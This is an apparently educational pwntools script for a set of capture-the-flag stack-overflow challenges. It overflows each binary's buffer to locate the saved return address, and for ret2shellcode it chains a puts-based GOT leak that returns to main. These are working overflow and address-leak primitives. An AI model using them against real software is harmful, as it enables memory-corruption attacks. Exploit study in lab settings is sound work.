#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Where is the return address?  (report 4.1 / 4.2 / 5.1)

For every offset the input is  <offset bytes of padding> <address of main>.
When the padding ends exactly at the return address, main()'s address makes
main() run again and an invalid address crashes the process.  Both must happen
for an offset to count, so the scan finds the exact distance between the buffer
and the return address without a debugger.
"""
import sys
import os
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "exploits"))
from common import *

context.log_level = "error"

TARGETS = [
    # challenge                     main        prompt printed before the read      bits
    ("01_ret2text/ret2text",         0x08048648, b"do you know anything?",          32),
    ("02_ret2shellcode/ret2shellcode", 0x0804852D, b"No system for you this time !!!", 32),
    ("03_ret2syscall/ret2syscall",   0x08048E24, b"What do you plan to do?",        32),
    ("04_ret2libc1/ret2libc1",       0x08048618, b"RET2LIBC >_<",                   32),
    ("05_ret2libc2/ret2libc2",       0x08048648, b"What do you think ?",            32),
    ("06_ret2libc3/ret2libc3",       0x08048618, b"Can you find it !?",             32),
    ("07_medium_ret2csu/level5",     0x400587,   b"Hello, World\n",                 64),
]


BAD = 0xDEADBEEF                                     # unmapped address


def probe(elf, prompt, offset, value):
    """Write <offset bytes of padding><value>; return what the target did.
    "again": main() ran a second time (its prompt appeared again);
    "signal": the process was killed by a signal; "other": anything else."""
    p = start(elf.path)
    p.recvuntil(prompt)
    p.sendline(b"A" * offset + (p32(value) if elf.bits == 32 else p64(value)))
    try:
        if p.recvuntil(prompt, timeout=0.6):
            p.kill()
            return "again"
    except EOFError:
        pass
    status = p.poll(True)
    p.kill()
    return "signal" if status is not None and status < 0 else "other"


def hit(elf, main, prompt, offset):
    """True if padding of `offset` bytes puts the value on the return address.
    main()'s address must make main() run again, and an invalid address must
    crash the process.  The second check matters: in the statically linked
    ret2syscall, main() also runs again whenever its saved ebp is overwritten,
    whatever the value is, so 0x6c (the saved ebp) would look like a hit."""
    return (probe(elf, prompt, offset, main) == "again"
            and probe(elf, prompt, offset, BAD) == "signal")


print("%-34s %-14s %s" % ("challenge", "bits", "offset of the return address"))
for rel, main, prompt, bits in TARGETS:
    elf = ELF(challenge(rel), checksec=False)
    context.binary = elf
    found = []
    for offset in range(0x60 if bits == 32 else 0x78, 0x80 if bits == 32 else 0xA0, 4):
        if hit(elf, main, prompt, offset):
            found.append(offset)
    print("%-34s %-14s %s" % (rel, "i386" if bits == 32 else "x86-64", ", ".join("0x%x" % o for o in found)))

# ret2shellcode, second main() frame: main is re-entered through puts()'s ret
elf = ELF(challenge("02_ret2shellcode/ret2shellcode"), checksec=False)
context.binary = elf
PUTS_PLT, GOT_PUTS, MAIN = 0x080483E0, 0x0804A014, 0x0804852D
prompt = b"No system for you this time !!!"
found = []
def second_frame(offset, value):
    p = start(elf.path)
    p.recvuntil(prompt)
    p.sendline(b"A" * 0x70 + p32(PUTS_PLT) + p32(MAIN) + p32(GOT_PUTS))   # leak, back to main
    p.recvuntil(prompt)
    p.sendline(b"A" * offset + p32(value))
    try:
        if p.recvuntil(prompt, timeout=0.6):
            p.kill()
            return "again"
    except EOFError:
        pass
    status = p.poll(True)
    p.kill()
    return "signal" if status is not None and status < 0 else "other"


for offset in range(0x5C, 0x80, 4):
    if second_frame(offset, MAIN) == "again" and second_frame(offset, BAD) == "signal":
        found.append(offset)
print("%-34s %-14s %s" % ("02_ret2shellcode, 2nd frame", "i386", ", ".join("0x%x" % o for o in found)))
